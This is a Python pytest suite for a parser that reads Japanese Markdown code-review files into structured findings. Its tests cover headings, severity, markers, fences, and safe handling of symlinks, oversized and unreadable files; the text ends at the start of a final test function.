import hashlib
import os
import shutil
import socket
import stat
import subprocess
from pathlib import Path
from typing import NoReturn

import pytest

from tools.review_triage import inputs
from tools.review_triage.inputs import REVIEW_FILE_BYTE_LIMIT, ReviewInputError, load_reviews
from tools.review_triage.models import (
    FindingStatus,
    Marker,
    Repository,
    ReviewBatch,
    ReviewFinding,
    Severity,
    finding_key,
)

REVIEWED_HEAD = "a" * 40
MINIMAL = (
    "- 対象: PR #999 / head `aaaaaaaaaaaa` / 2026-09-22\n"
    "\n"
    "## Low\n"
    "\n"
    "### L-1: 最小の指摘\n"
    "\n"
    "- 位置: `a.py:1`\n"
    "- 検出時 HEAD: `aaaaaaaaaaaa`\n"
    "- 内容: 合成データ。\n"
    "- 根拠: 合成データ。\n"
    "- 推奨対応: なし。\n"
)


def _review_dir(tmp_path: Path, files: dict[str, str], name: str = "pr-999-runtime") -> Path:
    directory = tmp_path / name
    directory.mkdir(parents=True)
    for file_name, text in files.items():
        (directory / file_name).write_text(text, encoding="utf-8")
    return directory


def _load(directory: Path) -> ReviewBatch:
    return load_reviews(directory, repository=Repository.PARENT, reviewed_head=REVIEWED_HEAD)


FIXTURES = Path(__file__).parent / "fixtures" / "input"
SYNTHETIC = FIXTURES / "pr-901-synthetic"
ODD = FIXTURES / "pr-902-odd"
HEADER_LINE = "- 対象: PR #999 / head `aaaaaaaaaaaa` / 2026-09-22"
ACTIVE_FIELDS = ("位置", "検出時 HEAD", "内容", "根拠", "推奨対応")
RESOLVED_FIELDS = ("検出時 HEAD", "解消確認時 HEAD", "確認根拠")


def _line_of(path: Path, prefix: str, occurrence: int = 1) -> int:
    """fixture の中で ``prefix`` で始まる ``occurrence`` 番目の行番号（1 始まり）。行番号を手で数えないため。"""
    seen = 0
    for number, line in enumerate(path.read_text(encoding="utf-8").split("\n"), start=1):
        if line.startswith(prefix):
            seen += 1
            if seen == occurrence:
                return number
    raise AssertionError(f"{prefix!r} (occurrence {occurrence}) not found in {path.name}")


def _by_id(batch: ReviewBatch) -> dict[str, ReviewFinding]:
    return {finding.finding_id: finding for finding in batch.findings}


def _number(text: str, line: str) -> int:
    """実行時に組み立てた本文 ``text`` の中で ``line`` と一致する最初の行の行番号（1 始まり）。"""
    return text.split("\n").index(line) + 1


def test_default_file_limit_is_one_megabyte() -> None:
    assert REVIEW_FILE_BYTE_LIMIT == 1_000_000


def test_rejects_bad_reviewed_head_repository_and_review_dir(tmp_path: Path) -> None:
    directory = _review_dir(tmp_path, {"ok.md": MINIMAL})
    for head in ("", "abc123", "A" * 40, "a" * 41, "g" * 12, "a" * 12 + "\n"):
        with pytest.raises(ReviewInputError):
            load_reviews(directory, repository=Repository.PARENT, reviewed_head=head)
    with pytest.raises(ReviewInputError):
        load_reviews(
            directory,
            repository="usaturn/other",  # pyright: ignore[reportArgumentType]
            reviewed_head=REVIEWED_HEAD,
        )
    with pytest.raises(ReviewInputError):
        _load(tmp_path / "missing")
    with pytest.raises(ReviewInputError):
        _load(directory / "ok.md")
    link = tmp_path / "linked-dir"
    link.symlink_to(directory, target_is_directory=True)
    with pytest.raises(ReviewInputError):
        _load(link)


def test_root_directory_is_rejected_without_listing_it(monkeypatch: pytest.MonkeyPatch) -> None:
    # `/` は resolve() 後の名前が空なので、一覧を取る前に ReviewInputError で止まる
    def refuse_listing(self: Path) -> NoReturn:
        raise AssertionError(f"{self} must not be listed")

    monkeypatch.setattr(Path, "iterdir", refuse_listing)
    with pytest.raises(ReviewInputError):
        _load(Path("/"))


def test_accepts_repository_given_as_string(tmp_path: Path) -> None:
    directory = _review_dir(tmp_path, {"ok.md": MINIMAL})
    batch = load_reviews(
        directory,
        repository="usaturn/maatlog",  # pyright: ignore[reportArgumentType]
        reviewed_head=REVIEWED_HEAD,
    )
    assert batch.repository is Repository.PUBLIC
    assert batch.review_dir == "pr-999-runtime"
    assert batch.reviewed_head == REVIEWED_HEAD
    assert [review_file.source_file for review_file in batch.files] == ["ok.md"]
    assert batch.files[0].model_name == "ok"


def test_skips_entries_it_must_not_read(tmp_path: Path) -> None:
    outside = tmp_path / "outside.md"
    outside.write_text(MINIMAL, encoding="utf-8")
    directory = _review_dir(tmp_path, {"ok.md": MINIMAL, ".hidden.md": MINIMAL, "notes.txt": "memo"})
    (directory / "link.md").symlink_to(outside)
    (directory / "sub").mkdir()
    os.mkfifo(directory / "pipe.md")
    (directory / "bad.md").write_bytes(b"\xff\xfe broken")
    batch = _load(directory)
    assert [review_file.source_file for review_file in batch.files] == ["ok.md"]
    assert batch.anomalies == (
        ".hidden.md: ignored hidden entry",
        "bad.md: skipped, not valid UTF-8",
        "link.md: skipped symlink",
        "notes.txt: ignored non-markdown entry",
        "pipe.md: skipped non-regular file",
        "sub: ignored directory",
    )


def test_skip_conditions_are_checked_in_table_order(tmp_path: Path) -> None:
    # hidden → symlink → ディレクトリ → 非 md の順に判定する。先に当てはまった理由だけを記録する
    outside = tmp_path / "outside.md"
    outside.write_text(MINIMAL, encoding="utf-8")
    directory = _review_dir(tmp_path, {"ok.md": MINIMAL})
    (directory / "x.txt").symlink_to(outside)
    (directory / "d.md").mkdir()
    (directory / ".l.md").symlink_to(outside)
    batch = _load(directory)
    assert [review_file.source_file for review_file in batch.files] == ["ok.md"]
    assert batch.anomalies == (
        ".l.md: ignored hidden entry",
        "d.md: ignored directory",
        "x.txt: skipped symlink",
    )


def test_skips_oversized_files_without_truncating(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    directory = _review_dir(tmp_path, {"big.md": MINIMAL})
    monkeypatch.setattr(inputs, "REVIEW_FILE_BYTE_LIMIT", 64)
    batch = _load(directory)
    assert batch.files == ()
    assert batch.findings == ()
    assert batch.anomalies == ("big.md: skipped, larger than 64 bytes", "no review files")


def _report_lstat(monkeypatch: pytest.MonkeyPatch, entry: Path, reported: os.stat_result) -> None:
    """``entry`` の ``os.lstat`` だけ ``reported`` を返す。lstat の後で項目が差し替えられた状況を再現する。"""
    real_lstat = os.lstat

    def fake_lstat(path: str | os.PathLike[str], *, dir_fd: int | None = None) -> os.stat_result:
        if os.fspath(path) == os.fspath(entry):
            return reported
        return real_lstat(path, dir_fd=dir_fd)

    monkeypatch.setattr(os, "lstat", fake_lstat)


def test_entry_swapped_to_a_symlink_after_lstat_is_not_followed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    outside = tmp_path / "outside.md"
    outside.write_text(MINIMAL.replace("最小の指摘", "outside-only-title"), encoding="utf-8")
    directory = _review_dir(tmp_path, {})
    swap = directory / "swap.md"
    swap.symlink_to(outside)
    # lstat は review_dir の外にある通常ファイルの情報を返すが、open は O_NOFOLLOW でリンクをたどらない
    _report_lstat(monkeypatch, swap, os.lstat(outside))
    batch = _load(directory)
    monkeypatch.undo()
    assert batch.anomalies == ("swap.md: skipped, unreadable (OSError)", "no review files")
    assert (batch.files, batch.findings, batch.unparsed) == ((), (), ())
    assert "outside-only-title" not in batch.model_dump_json()


def test_file_larger_than_its_lstat_size_is_skipped_without_truncating(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    directory = _review_dir(tmp_path, {"grown.md": MINIMAL})
    grown = directory / "grown.md"
    fields = list(os.lstat(grown))
    fields[stat.ST_SIZE] = 1
    # lstat の時点では上限以下に見えても、開いた後の大きさで判定し、切り詰めて読まない
    monkeypatch.setattr(inputs, "REVIEW_FILE_BYTE_LIMIT", 64)
    _report_lstat(monkeypatch, grown, os.stat_result(fields))
    batch = _load(directory)
    monkeypatch.undo()
    assert (batch.files, batch.findings) == ((), ())
    assert batch.anomalies == ("grown.md: skipped, larger than 64 bytes", "no review files")


@pytest.mark.skipif(os.geteuid() == 0, reason="root can read files without permission bits")
def test_records_unreadable_files(tmp_path: Path) -> None:
    directory = _review_dir(tmp_path, {"locked.md": MINIMAL, "ok.md": MINIMAL})
    locked = directory / "locked.md"
    locked.chmod(0)
    try:
        batch = _load(directory)
    finally:
        locked.chmod(stat.S_IRUSR | stat.S_IWUSR)
    assert [review_file.source_file for review_file in batch.files] == ["ok.md"]
    assert batch.anomalies == ("locked.md: skipped, unreadable (PermissionError)",)


def test_empty_directory_reports_no_review_files(tmp_path: Path) -> None:
    batch = _load(_review_dir(tmp_path, {}))
    assert batch.files == ()
    assert batch.anomalies == ("no review files",)


def test_reads_header_and_review_history() -> None:
    batch = _load(SYNTHETIC)
    files = {review_file.source_file: review_file for review_file in batch.files}
    assert list(files) == ["alpha-model.md", "beta-model.md", "gamma-model.md"]
    alpha, beta, gamma = files["alpha-model.md"], files["beta-model.md"], files["gamma-model.md"]
    assert (alpha.model_name, alpha.target_pr, alpha.header_head, alpha.header_date) == (
        "alpha-model",
        901,
        "aaaaaaaaaaaa",
        "2026-09-20",
    )
    assert [(row.reviewed_at, row.head, row.mode) for row in alpha.history] == [
        ("2026-09-19T01:00:00Z", "999999999999", "Initial"),
        ("2026-09-20T02:00:00Z", "aaaaaaaaaaaa", "Update"),
    ]
    assert (beta.target_pr, beta.header_head, beta.header_date) == (901, "bbbbbbbbbbbb", "2026-09-18")
    assert [row.head for row in beta.history] == ["bbbbbbbbbbbb"]
    assert (gamma.target_pr, gamma.header_head, gamma.header_date) == (901, "aaaaaaaaaaaa", "2026-09-20")


@pytest.mark.parametrize(
    ("first_line", "expected"),
    [
        ("- 対象: PR #12 / head `0123456789ab` / 2026-09-01", (12, "0123456789ab", "2026-09-01")),
        ("- 対象: PR #12 / head 0123456789ab / 2026-09-01 08:32 UTC", (12, "0123456789ab", "2026-09-01")),
        (
            "- 対象: [PR #12](https://example.invalid/pull/12) / head `0123456789ab` / 2026-09-01",
            (12, "0123456789ab", "2026-09-01"),
        ),
        ("# PR #12 レビュー", (None, None, None)),
        ("- 対象: local main `0123456`...HEAD `89abcde` / 2026-08-01", (None, None, None)),
        ("- 対象: PR #0 / head `0123456789ab` / 2026-09-01", (None, None, None)),
    ],
)
def test_header_line_variants(
    tmp_path: Path, first_line: str, expected: tuple[int | None, str | None, str | None]
) -> None:
    directory = _review_dir(tmp_path, {"m.md": first_line + "\n\n## Summary\n\n本文。\n"})
    batch = load_reviews(directory, repository=Repository.PARENT, reviewed_head="0123456789ab")
    review_file = batch.files[0]
    assert (review_file.target_pr, review_file.header_head, review_file.header_date) == expected
    assert ("m.md:1: unrecognized header line" in batch.anomalies) == (expected[0] is None)


def test_history_rows_with_an_empty_first_or_third_cell_are_recorded(tmp_path: Path) -> None:
    empty_first = "|  | `aaaaaaaaaaaa` | Initial |"
    empty_third = "| 2026-09-21T00:00:00Z | `aaaaaaaaaaaa` |  |"
    four_cells = "|| 2026-09-22T00:00:00Z | `aaaaaaaaaaaa` | Update |"
    text = "\n".join(
        [
            HEADER_LINE,
            "",
            "## Review history",
            "",
            "| Reviewed at (UTC) | HEAD | Mode |",
            "| --- | --- | --- |",
            empty_first,
            empty_third,
            four_cells,
            "| 2026-09-22T01:00:00Z | `aaaaaaaaaaaa` | Update |",
            "",
        ]
    )
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    assert [(row.reviewed_at, row.head, row.mode) for row in batch.files[0].history] == [
        ("2026-09-22T01:00:00Z", "aaaaaaaaaaaa", "Update")
    ]
    assert batch.anomalies == tuple(
        f"m.md:{_number(text, row)}: unrecognized review history row" for row in (empty_first, empty_third, four_cells)
    )


def test_parses_active_resolved_and_pending_findings() -> None:
    batch = _load(SYNTHETIC)
    assert [finding.finding_id for finding in batch.findings] == [
        "alpha-model/active/L-1",
        "alpha-model/active/I-1",
        "alpha-model/active/I-2",
        "alpha-model/resolved/I-1",
        "beta-model/active/M-1",
        "beta-model/active/L-1",
        "beta-model/active/L-1~2",
        "beta-model/active/M-2",
        "beta-model/pending/I-3",
    ]
    assert [finding.finding_id for finding in batch.active_findings()] == [
        "alpha-model/active/L-1",
        "alpha-model/active/I-1",
        "alpha-model/active/I-2",
        "beta-model/active/M-1",
        "beta-model/active/L-1",
        "beta-model/active/L-1~2",
        "beta-model/active/M-2",
    ]
    findings = _by_id(batch)
    resolved = findings["alpha-model/resolved/I-1"]
    assert (resolved.status, resolved.severity, resolved.marker, resolved.missing) == (
        FindingStatus.RESOLVED,
        Severity.INFO,
        Marker.NONE,
        (),
    )
    assert resolved.finding_key != findings["alpha-model/active/I-1"].finding_key
    pending = findings["beta-model/pending/I-3"]
    assert (pending.status, pending.severity, pending.detected_head, pending.missing) == (
        FindingStatus.PENDING,
        Severity.INFO,
        "999999999999",
        (),
    )


def test_severity_comes_from_the_section_or_the_code_letter(tmp_path: Path) -> None:
    text = "\n".join(
        [
            HEADER_LINE,
            "",
            "## Critical",
            "",
            "### C-1: 重大な指摘",
            "",
            "## High",
            "",
            "### H-1: 高い指摘",
            "",
            "## Resolved findings",
            "",
            "### H-2: 解消した高い指摘",
            "",
            "### CR-1: 英字 2 文字の code",
            "",
            "## Pending previous findings",
            "",
            "### M-3: 持ち越した指摘",
            "",
            "- 内容: 合成データ。",
            "",
        ]
    )
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    assert [(finding.finding_id, finding.status, finding.severity, finding.missing) for finding in batch.findings] == [
        ("m/active/C-1", FindingStatus.ACTIVE, Severity.CRITICAL, ACTIVE_FIELDS),
        ("m/active/H-1", FindingStatus.ACTIVE, Severity.HIGH, ACTIVE_FIELDS),
        ("m/resolved/H-2", FindingStatus.RESOLVED, Severity.HIGH, RESOLVED_FIELDS),
        ("m/resolved/CR-1", FindingStatus.RESOLVED, Severity.UNKNOWN, RESOLVED_FIELDS),
        ("m/pending/M-3", FindingStatus.PENDING, Severity.MEDIUM, ("位置", "検出時 HEAD", "根拠", "推奨対応")),
    ]
    assert batch.anomalies == ()


def test_finding_fields_lines_and_body() -> None:
    batch = _load(SYNTHETIC)
    alpha_path = SYNTHETIC / "alpha-model.md"
    finding = _by_id(batch)["alpha-model/active/L-1"]
    assert finding.line_start == _line_of(alpha_path, "### L-1:")
    assert finding.line_end == _line_of(alpha_path, "```", occurrence=2)
    lines = alpha_path.read_text(encoding="utf-8").split("\n")
    assert finding.body == "\n".join(lines[finding.line_start - 1 : finding.line_end])
    assert "### L-9: フェンス内の見出しは指摘ではない" in finding.body
    assert (finding.severity, finding.status, finding.code, finding.marker) == (
        Severity.LOW,
        FindingStatus.ACTIVE,
        "L-1",
        Marker.VERIFIED,
    )
    assert finding.title == "`widget.py` の境界値で 0 除算になる"
    assert finding.location == "`src/widget.py:10-12`"
    assert finding.content == (
        "`ratio()` は `count` が 0 のとき `total / count` を計算する。\n呼び出し元は空の一覧でも `ratio()` を呼ぶ。"
    )
    assert finding.evidence == "`src/widget.py:11` を読み、空の一覧で `ZeroDivisionError` になることを確認した。"
    # フェンス内の行は箇条の継続行なので、直後のフェンスまでが推奨対応の値になる
    assert finding.recommendation == (
        "`count == 0` のとき 0 を返す分岐を足し、テストで固定する。\n"
        "\n"
        "```md\n"
        "## Low\n"
        "### L-9: フェンス内の見出しは指摘ではない\n"
        "```"
    )
    assert (finding.reviewed_head, finding.detected_head, finding.missing) == ("aaaaaaaaaaaa", "999999999999", ())
    assert (finding.repository, finding.review_dir, finding.source_file, finding.model_name) == (
        Repository.PARENT,
        "pr-901-synthetic",
        "alpha-model.md",
        "alpha-model",
    )
    assert finding.finding_key == finding_key(Repository.PARENT, "pr-901-synthetic", "alpha-model/active/L-1")


def test_markers_missing_fields_and_recorded_anomalies() -> None:
    batch = _load(SYNTHETIC)
    findings = _by_id(batch)
    beta_path = SYNTHETIC / "beta-model.md"
    assert findings["alpha-model/active/I-1"].marker is Marker.NONE
    assert findings["alpha-model/active/I-1"].missing == ("推奨対応",)
    assert findings["alpha-model/active/I-2"].marker is Marker.CONFIRM_RECOMMENDED
    medium = findings["beta-model/active/M-1"]
    assert (medium.marker, medium.severity, medium.location, medium.missing) == (
        Marker.DESIGN_JUDGMENT,
        Severity.MEDIUM,
        None,
        ("位置",),
    )
    assert medium.reviewed_head == "bbbbbbbbbbbb"
    assert findings["beta-model/active/L-1"].detected_head is None
    second = findings["beta-model/active/L-1~2"]
    assert (second.code, second.marker, second.location) == ("L-1", Marker.NONE, "`src/tmp.py:20`")
    assert second.title == "同じ番号を 2 回使った指摘【検証済み・既出】"
    assert findings["beta-model/active/M-2"].severity is Severity.LOW
    first_line = _line_of(beta_path, "### L-1:")
    second_line = _line_of(beta_path, "### L-1:", occurrence=2)
    assert batch.anomalies == (
        f"beta-model.md: header head bbbbbbbbbbbb differs from reviewed_head {REVIEWED_HEAD}",
        f"beta-model.md:{_line_of(beta_path, '| 2026-09-18T09:00:00Z')}: unrecognized review history row",
        f"beta-model.md:{first_line}: unrecognized 検出時 HEAD value",
        f"beta-model.md:{second_line}: unknown marker 【検証済み・既出】",
        f"beta-model.md:{_line_of(beta_path, '- 位置: `src/tmp.py:21`')}: duplicate field 位置; first value kept",
        f"beta-model.md:{second_line}: duplicate finding id beta-model/active/L-1; renamed to beta-model/active/L-1~2",
        f"beta-model.md:{_line_of(beta_path, '### M-2:')}: code M-2 does not match section Low",
    )


def test_marker_is_split_at_the_first_opening_after_the_last_inner_closing(tmp_path: Path) -> None:
    # 末尾の 】 と、その手前にある最後の 】 より後で最初の 【 との間をマーカとする。
    # 閉じない 【 を大量に並べた見出しも同じ規則で title・marker・anomaly を決める（時間は assert しない）
    many = 20_000
    # (見出しの題名部分, title, marker, anomaly unknown marker 【...】 の中身。anomaly がなければ None)
    cases: list[tuple[str, str, Marker, str | None]] = [
        ("a【b【c】", "a【b【c】", Marker.NONE, "b【c"),
        ("a】【b】", "a】【b】", Marker.NONE, "b"),
        ("a】【検証済み】", "a】", Marker.VERIFIED, None),
        ("a【b】【要設計判断】", "a【b】", Marker.DESIGN_JUDGMENT, None),
        ("a【検証済み】【確認推奨】", "a【検証済み】", Marker.CONFIRM_RECOMMENDED, None),
        ("a【【検証済み】", "a【【検証済み】", Marker.NONE, "【検証済み"),
        ("a【検証済み】 b", "a【検証済み】 b", Marker.NONE, None),
        ("a 【確認推奨】", "a", Marker.CONFIRM_RECOMMENDED, None),
        ("【】", "【】", Marker.NONE, ""),
        ("【" * many, "【" * many, Marker.NONE, None),
        ("【" * many + "】", "【" * many + "】", Marker.NONE, "【" * (many - 1)),
        ("【" * many + "】【検証済み】", "【" * many + "】", Marker.VERIFIED, None),
    ]
    headings = [f"### L-{number}: {rest}" for number, (rest, _, _, _) in enumerate(cases, start=1)]
    text = "\n\n".join([HEADER_LINE, "## Low", *headings]) + "\n"
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    assert [(finding.title, finding.marker) for finding in batch.findings] == [
        (title, marker) for _, title, marker, _ in cases
    ]
    assert batch.anomalies == tuple(
        f"m.md:{_number(text, heading)}: unknown marker 【{name}】"
        for heading, (_, _, _, name) in zip(headings, cases, strict=True)
        if name is not None
    )
    assert batch.unparsed == ()


def test_duplicate_field_anomaly_only_for_fields_whose_values_are_used(tmp_path: Path) -> None:
    text = "\n".join(
        [
            MINIMAL.removesuffix("\n"),
            "- 備考: 一つ目。",
            "- 備考: 二つ目。",
            "- 内容: 二つ目の内容。",
            "",
            "## Resolved findings",
            "",
            "### L-2: 解消した指摘",
            "",
            "- 検出時 HEAD: `aaaaaaaaaaaa`",
            "- 解消確認時 HEAD: `aaaaaaaaaaaa`",
            "- 確認根拠: 一つ目。",
            "- 確認根拠: 二つ目。",
            "",
        ]
    )
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    active, resolved = batch.findings
    assert active.content == "合成データ。"
    assert "- 備考: 二つ目。" in active.body
    assert (active.missing, resolved.missing) == ((), ())
    assert batch.anomalies == (
        f"m.md:{_number(text, '- 内容: 二つ目の内容。')}: duplicate field 内容; first value kept",
        f"m.md:{_number(text, '- 確認根拠: 二つ目。')}: duplicate field 確認根拠; first value kept",
    )


def test_third_finding_with_the_same_code_is_renamed_with_suffix_3(tmp_path: Path) -> None:
    text = MINIMAL + "\n### L-1: 二つ目\n\n### L-1: 三つ目\n"
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    assert [finding.finding_id for finding in batch.findings] == ["m/active/L-1", "m/active/L-1~2", "m/active/L-1~3"]
    assert [finding.title for finding in batch.findings] == ["最小の指摘", "二つ目", "三つ目"]
    assert batch.anomalies == (
        f"m.md:{_number(text, '### L-1: 二つ目')}: duplicate finding id m/active/L-1; renamed to m/active/L-1~2",
        f"m.md:{_number(text, '### L-1: 三つ目')}: duplicate finding id m/active/L-1; renamed to m/active/L-1~3",
    )


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("a" * 41, None),
        ("aaaaaaaZ", None),
        ("`bbbbbbb` の時点", "bbbbbbb"),
    ],
)
def test_detected_head_value_boundaries(tmp_path: Path, value: str, expected: str | None) -> None:
    text = MINIMAL.replace("- 検出時 HEAD: `aaaaaaaaaaaa`", f"- 検出時 HEAD: {value}")
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    [finding] = batch.findings
    assert finding.detected_head == expected
    anomaly = f"m.md:{_number(text, '### L-1: 最小の指摘')}: unrecognized 検出時 HEAD value"
    assert batch.anomalies == ((anomaly,) if expected is None else ())


def test_names_and_section_titles_are_read_literally(tmp_path: Path) -> None:
    text = "\n".join(
        [
            HEADER_LINE,
            "",
            "# Review history",
            "",
            "| Reviewed at (UTC) | HEAD | Mode |",
            "| --- | --- | --- |",
            "| 2026-09-20T00:00:00Z | `aaaaaaaaaaaa` | Initial |",
            "| broken row |",
            "",
            "## Low  ",
            "",
            "### L-1: 箇条名の後ろに空白がある指摘",
            "",
            "- 位置 : `a.py:1`",
            "- 検出時 HEAD: `aaaaaaaaaaaa`",
            "- 内容: 合成データ。",
            "- 根拠: 合成データ。",
            "- 推奨対応: なし。",
            "",
            "##  Low",
            "",
            "### L-2: 節名の前に空白が 2 つある",
            "",
        ]
    )
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    # (c) `# Review history` は履歴の節ではない
    assert batch.files[0].history == ()
    # (a) 箇条名は空白を除かずに照合する
    [finding] = batch.findings
    assert (finding.finding_id, finding.location, finding.missing) == ("m/active/L-1", None, ("位置",))
    # (b) `## ` の後ろは末尾の空白だけ除く
    heading = _number(text, "### L-2: 節名の前に空白が 2 つある")
    assert [(block.line_start, block.line_end, block.reason) for block in batch.unparsed] == [
        (heading, heading, "finding heading outside a finding section")
    ]
    assert batch.anomalies == ()


def test_no_findings_statements_are_neither_findings_nor_unparsed() -> None:
    batch = _load(SYNTHETIC)
    assert {finding.source_file for finding in batch.findings} == {"alpha-model.md", "beta-model.md"}
    gamma = next(review_file for review_file in batch.files if review_file.source_file == "gamma-model.md")
    assert [row.head for row in gamma.history] == ["aaaaaaaaaaaa"]
    assert batch.unparsed == ()


@pytest.mark.parametrize(
    ("statement", "skipped"),
    [
        ("なし" + "あ" * 38, True),
        ("なし" + "あ" * 39, False),
        ("省略", True),
        ("N/A", True),
        ("None", True),
        ("UTF-8 なし", False),
        ("なし\n（前回と同じ）", False),
    ],
)
def test_no_findings_statement_boundaries(tmp_path: Path, statement: str, skipped: bool) -> None:
    text = f"{HEADER_LINE}\n\n## Info\n\n{statement}\n\n### I-1: 後続の指摘\n"
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    first = _number(text, statement.split("\n")[0])
    last = first + statement.count("\n")
    expected = [] if skipped else [(first, last, "text outside a finding heading")]
    assert [(block.line_start, block.line_end, block.reason) for block in batch.unparsed] == expected
    assert [finding.finding_id for finding in batch.findings] == ["m/active/I-1"]
    assert batch.anomalies == ()


def test_keeps_unrecognised_blocks_as_unparsed() -> None:
    batch = _load(ODD)
    path = ODD / "delta-model.md"
    lines = path.read_text(encoding="utf-8").split("\n")
    info_first = _line_of(path, "実行可能な新規指摘")
    bullet = _line_of(path, "- `widget.py`")
    carried = _line_of(path, "なし（前回 active")
    assert [(block.line_start, block.line_end, block.reason) for block in batch.unparsed] == [
        (
            _line_of(path, "### L-5:"),
            _line_of(path, "- 内容: 指摘の節の外にある。"),
            "finding heading outside a finding section",
        ),
        (_line_of(path, "### L-2:"), _line_of(path, "- 内容: 題名のない見出し。"), "finding heading without title"),
        (_line_of(path, "### L-3 "), _line_of(path, "- 内容: 形式外の見出し。"), "unrecognized finding heading"),
        (info_first, info_first, "text outside a finding heading"),
        (bullet, bullet, "text outside a finding heading"),
        (carried, carried, "text outside a finding heading"),
        (_line_of(path, "```text"), _line_of(path, "未閉じのフェンス"), "text outside a finding heading"),
        (_line_of(path, "### L-1(a):"), _line_of(path, "- 確認根拠: 形式外。"), "unrecognized finding heading"),
        (
            _line_of(path, "### PR #7 M-1:"),
            _line_of(path, "- 確認根拠: 形式外。", occurrence=2),
            "unrecognized finding heading",
        ),
    ]
    for block in batch.unparsed:
        text = "\n".join(lines[block.line_start - 1 : block.line_end])
        assert block.text_sha256 == hashlib.sha256(text.encode("utf-8")).hexdigest()
        assert block.source_file == "delta-model.md"
    assert [finding.finding_id for finding in batch.findings] == ["delta-model/active/I-4"]
    late = batch.findings[0]
    assert (late.reviewed_head, late.detected_head, late.location) == (None, "cccccccccccc", "`src/late.py:2`")
    assert batch.anomalies == (
        "delta-model.md:1: unrecognized header line",
        f"delta-model.md:{_line_of(path, '```text')}: unclosed code fence ignored",
        "notes.txt: ignored non-markdown entry",
    )


def test_headings_inside_fences_are_not_structure(tmp_path: Path) -> None:
    text = MINIMAL + "\n~~~markdown\n## Critical\n### C-1: フェンス内\n~~~\n"
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    assert [finding.finding_id for finding in batch.findings] == ["m/active/L-1"]
    assert "### C-1: フェンス内" in batch.findings[0].body
    assert batch.findings[0].recommendation == "なし。\n\n~~~markdown\n## Critical\n### C-1: フェンス内\n~~~"
    assert batch.unparsed == ()


def test_indented_fences_inside_a_bullet_hide_headings(tmp_path: Path) -> None:
    hidden = ["## Critical", "### C-1: x"]
    text = "\n".join(
        [
            HEADER_LINE,
            "",
            "## Low",
            "",
            "### L-1: 字下げしたフェンスを含む指摘",
            "",
            "- 位置: `a.py:1`",
            "- 内容: 次の抜粋を参照する。",
            "",
            "  ```md",
            *hidden,
            "  ```",
            "",
            "    ~~~",
            *hidden,
            "    ~~~",
            "",
            "\t```",
            *hidden,
            "\t```",
            "- 根拠: 合成データ。",
            "- 推奨対応: なし。",
            "- 検出時 HEAD: `aaaaaaaaaaaa`",
            "",
        ]
    )
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    [finding] = batch.findings
    assert finding.finding_id == "m/active/L-1"
    assert (batch.unparsed, batch.anomalies) == ((), ())
    assert finding.content == "\n".join(
        [
            "次の抜粋を参照する。",
            "",
            "```md",
            *hidden,
            "```",
            "",
            "  ~~~",
            *hidden,
            "  ~~~",
            "",
            "\t```",
            *hidden,
            "\t```",
        ]
    )
    assert (finding.evidence, finding.recommendation, finding.detected_head, finding.missing) == (
        "合成データ。",
        "なし。",
        "aaaaaaaaaaaa",
        (),
    )


def test_many_unclosed_fences_are_each_recorded(tmp_path: Path) -> None:
    # 長い開始の後に短い開始が来る場合と、閉じないと分かった長さ以上の開始が来る場合の両方を通す。
    # 閉じない ` の開始は最短でも 4 個なので、後ろの 3 個の ``` フェンスは閉じたフェンスとして扱われる
    openers = ["`````text", "~~~~~text", "````text", "~~~~text", "~~~text"] * 400
    text = (
        MINIMAL.replace("## Low\n", "## Summary\n\n" + "\n".join(openers) + "\n\n## Low\n")
        + "\n```md\n## Critical\n```\n"
    )
    batch = _load(_review_dir(tmp_path, {"m.md": text}))
    opener_set = set(openers)
    opener_lines = [number for number, line in enumerate(text.split("\n"), start=1) if line in opener_set]
    assert len(opener_lines) == 2000
    assert batch.anomalies == tuple(f"m.md:{number}: unclosed code fence ignored" for number in opener_lines)
    assert [finding.finding_id for finding in batch.findings] == ["m/active/L-1"]
    assert (batch.findings[0].recommendation, batch.findings[0].missing) == ("なし。\n\n```md\n## Critical\n```", ())
    assert batch.unparsed == ()


def test_full_width_colon_crlf_and_missing_final_newline(tmp_path: Path) -> None:
    plain = _load(_review_dir(tmp_path / "plain", {"m.md": MINIMAL}))
    variant_dir = _review_dir(tmp_path / "variant", {})
    variant_text = "\ufeff" + MINIMAL.replace("### L-1: ", "### L-1：").replace("\n", "\r\n").removesuffix("\r\n")
    (variant_dir / "m.md").write_bytes(variant_text.encode("utf-8"))
    variant = _load(variant_dir)
    [expected], [got] = plain.findings, variant.findings
    assert (got.finding_id, got.title, got.line_start, got.line_end) == (
        expected.finding_id,
        expected.title,
        expected.line_start,
        expected.line_end,
    )
    assert got.body == expected.body.replace("### L-1: ", "### L-1：")
    assert got.recommendation == "なし。"
    assert (variant.files[0].target_pr, variant.files[0].header_head) == (999, "aaaaaaaaaaaa")
    assert variant.anomalies == ()


def test_empty_file_is_read_without_findings(tmp_path: Path) -> None:
    batch = _load(_review_dir(tmp_path, {"empty.md": ""}))
    assert [review_file.source_file for review_file in batch.files] == ["empty.md"]
    assert (batch.findings, batch.unparsed) == ((), ())
    assert batch.anomalies == ("empty.md:1: unrecognized header line",)


def _refuse(*args: object, **kwargs: object) -> NoReturn:
    raise AssertionError("network and subprocess use are not allowed")


def test_same_input_gives_same_batch_on_any_host(tmp_path: Path) -> None:
    first_dir = tmp_path / "one" / "pr-901-synthetic"
    second_dir = tmp_path / "two" / "pr-901-synthetic"
    shutil.copytree(SYNTHETIC, first_dir)
    shutil.copytree(SYNTHETIC, second_dir)
    first, second = _load(first_dir), _load(second_dir)
    assert first.model_dump() == second.model_dump()
    assert first.model_dump() == _load(SYNTHETIC).model_dump()
    for finding in first.findings:
        assert finding.finding_key == finding_key(Repository.PARENT, "pr-901-synthetic", finding.finding_id)


def test_reads_only_direct_children_without_network_subprocess_or_writes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
